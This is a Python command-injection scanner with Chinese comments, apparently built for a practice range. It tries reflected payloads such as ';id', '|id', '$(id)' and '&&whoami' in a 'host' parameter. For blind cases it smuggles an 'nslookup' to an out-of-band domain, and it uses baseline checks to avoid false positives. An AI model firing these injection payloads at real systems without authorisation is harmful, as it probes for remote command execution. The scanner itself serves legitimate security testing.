"""命令注入 hunter（CMDI）：回显型抓输出，盲型看带外 sink。

判定（两种都要，各命中一次算通过）
    回显型  /ping?host=127.0.0.1;id   -> 响应里出现 `uid=<数字>(` 这类强特征
    盲型    /dns?host=127.0.0.1;nslookup <marker>.<oast>
            -> sink（靶场 _sink / 真实 OAST 服务）里出现 marker

误报控制（这是本模块最容易被写坏的地方）
    ① 先跑 baseline_rounds(默认 5) 次 **正常参数**：只要有一次正常请求就带强特征，
       整轮判为"基线被污染"，直接不报（把靶场/目标自身的问题和注入区分开）；
    ② 强特征只认 `uid=<数字>(` / `gid=<数字>(`：不认 "id" 这个单词，也不认普通回显；
    ③ 只有 2xx 才算命中，4xx/5xx 是服务端挡下来了。

payload 用四种分隔方式，覆盖 `;id`、`|id`、`$(id)`、反引号：不同后端会把其中某几种
当普通字符，所以必须逐个试，命中的那个 payload 要写进证据。
"""
from __future__ import annotations

import re
import uuid
from dataclasses import dataclass, field
from typing import Any, Callable, Iterable

import httpx

REFLECT_MARKER = re.compile(r"uid=(\d+)\(|gid=(\d+)\(")
PAYLOAD_TEMPLATES: tuple[str, ...] = (
    "{b};id",
    "{b}|id",
    "{b}$(id)",
    "{b}`id`",
    "{b}&&whoami",
)


@dataclass
class Attempt:
    endpoint: str
    parameter: str
    payload: str
    baseline: bool
    status: int | None = None
    hit: bool = False
    evidence: str = ""

    def as_dict(self) -> dict:
        return {
            "endpoint": self.endpoint,
            "parameter": self.parameter,
            "payload": self.payload,
            "baseline": self.baseline,
            "status": self.status,
            "hit": self.hit,
            "evidence": self.evidence[:300],
        }


class CmdiHunter:
    def __init__(
        self,
        base_url: str,
        *,
        client: httpx.Client | None = None,
        baseline: str = "127.0.0.1",
        oast_domain: str = "oast.aias.lab",
        baseline_rounds: int = 5,
        timeout: float = 10.0,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        self._client = client
        self._owns_client = client is None
        self.baseline = baseline
        self.oast_domain = oast_domain
        self.baseline_rounds = baseline_rounds
        self.timeout = timeout
        self.attempts: list[Attempt] = []

    @property
    def client(self) -> httpx.Client:
        if self._client is None:
            self._client = httpx.Client(timeout=self.timeout, trust_env=False)
        return self._client

    def close(self) -> None:
        if self._owns_client and self._client is not None:
            self._client.close()
            self._client = None

    def __enter__(self) -> "CmdiHunter":
        return self

    def __exit__(self, *exc: object) -> None:
        self.close()

    # -- 单次请求 -----------------------------------------------------------
    def _send(self, path: str, param: str, value: str, *, baseline: bool = False) -> Attempt:
        attempt = Attempt(endpoint=path, parameter=param, payload=value, baseline=baseline)
        try:
            resp = self.client.get(self.base_url + path, params={param: value})
        except Exception as exc:  # noqa: BLE001
            attempt.evidence = f"request failed: {type(exc).__name__}"
            self.attempts.append(attempt)
            return attempt
        attempt.status = resp.status_code
        match = REFLECT_MARKER.search(resp.text or "")
        attempt.hit = bool(match) and 200 <= resp.status_code < 300
        snippet = (resp.text or "")[:200].replace("\n", "\\n")
        attempt.evidence = f"GET {path}?{param}={value} -> {resp.status_code}: {snippet}"
        self.attempts.append(attempt)
        return attempt

    # -- 回显型 -------------------------------------------------------------
    def check_reflected(self, path: str = "/ping", param: str = "host") -> dict:
        baseline_attempts = [
            self._send(path, param, self.baseline, baseline=True)
            for _ in range(self.baseline_rounds)
        ]
        contaminated = [item.as_dict() for item in baseline_attempts if item.hit]
        if contaminated:
            return {
                "mode": "reflected",
                "endpoint": path,
                "parameter": param,
                "hit": False,
                "false_positive": len(contaminated),
                "detail": "baseline already contains command output; refusing to report",
                "baseline": contaminated,
                "attempts": [],
            }

        payload_attempts: list[Attempt] = []
        for template in PAYLOAD_TEMPLATES:
            payload = template.format(b=self.baseline)
            attempt = self._send(path, param, payload)
            payload_attempts.append(attempt)
            if attempt.hit:
                output = self._output_of(attempt)
                return {
                    "mode": "reflected",
                    "endpoint": path,
                    "parameter": param,
                    "hit": True,
                    "false_positive": 0,
                    "payload": payload,
                    "output": output,
                    "evidence": attempt.evidence,
                    "baseline": [item.as_dict() for item in baseline_attempts],
                    "attempts": [item.as_dict() for item in payload_attempts],
                }
        return {
            "mode": "reflected",
            "endpoint": path,
            "parameter": param,
            "hit": False,
            "false_positive": 0,
            "payload": None,
            "output": "",
            "evidence": "no injected output observed",
            "baseline": [item.as_dict() for item in baseline_attempts],
            "attempts": [item.as_dict() for item in payload_attempts],
        }

    def _output_of(self, attempt: Attempt) -> str:
        try:
            resp = self.client.get(
                self.base_url + attempt.endpoint, params={attempt.parameter: attempt.payload}
            )
            data = resp.json()
            if isinstance(data, dict):
                return str(data.get("output") or data.get("result") or resp.text)[:400]
            return resp.text[:400]
        except Exception:  # noqa: BLE001
            return attempt.evidence

    # -- 盲型 ---------------------------------------------------------------
    def _default_sink_reader(self) -> Callable[[], list[str]]:
        def reader() -> list[str]:
            resp = self.client.get(self.base_url + "/_sink")
            data = resp.json()
            if isinstance(data, dict):
                rows = data.get("lookups") or []
                return [str(row) for row in rows]
            return [str(row) for row in data or []]

        return reader

    def check_blind(
        self,
        path: str = "/dns",
        param: str = "host",
        sink_reader: Callable[[], Iterable[Any]] | None = None,
        oast_domain: str | None = None,
    ) -> dict:
        domain = oast_domain or self.oast_domain
        reader = sink_reader or self._default_sink_reader()
        before = [str(item) for item in (reader() or [])]
        marker = "aias" + uuid.uuid4().hex[:12]
        payload = f"{self.baseline};nslookup {marker}.{domain}"
        attempt = self._send(path, param, payload)
        after = [str(item) for item in (reader() or [])]
        new_entries = [item for item in after if item not in before]
        hit = any(marker in item for item in after)
        return {
            "mode": "blind",
            "endpoint": path,
            "parameter": param,
            "hit": hit,
            "false_positive": 0,
            "marker": marker,
            "oast_domain": domain,
            "payload": payload,
            "status": attempt.status,
            "sink_before": len(before),
            "sink_after": len(after),
            "new_sink_entries": new_entries[:5],
            "evidence": (
                f"GET {path}?{param}={payload} -> {attempt.status}; "
                f"sink {'contains' if hit else 'missing'} {marker}"
            ),
            "attempts": [attempt.as_dict()],
        }

    # -- 汇总 ---------------------------------------------------------------
    def run(
        self,
        reflected_path: str = "/ping",
        blind_path: str = "/dns",
        sink_reader: Callable[[], Iterable[Any]] | None = None,
    ) -> dict:
        reflected = self.check_reflected(reflected_path)
        blind = self.check_blind(blind_path, sink_reader=sink_reader)
        hits = []
        if reflected["hit"]:
            hits.append(
                {
                    "type": "command_injection",
                    "variant": "reflected",
                    "endpoint": reflected["endpoint"],
                    "payload": reflected["payload"],
                    "output": reflected["output"],
                }
            )
        if blind["hit"]:
            hits.append(
                {
                    "type": "command_injection",
                    "variant": "blind",
                    "endpoint": blind["endpoint"],
                    "payload": blind["payload"],
                    "marker": blind["marker"],
                }
            )
        return {
            "found": bool(hits),
            "hits": hits,
            "reflected": reflected,
            "blind": blind,
            "false_positive": reflected["false_positive"] + blind["false_positive"],
            "attempts": [item.as_dict() for item in self.attempts],
        }

    @staticmethod
    def to_events(result: dict) -> list[dict]:
        events: list[dict] = []
        for hit in result.get("hits", []):
            events.append({"type": "cmdi_hit", "payload": hit})
        if not result.get("hits"):
            events.append(
                {
                    "type": "cmdi_not_found",
                    "payload": {
                        "reflected": result.get("reflected", {}).get("evidence"),
                        "blind": result.get("blind", {}).get("evidence"),
                    },
                }
            )
        return events
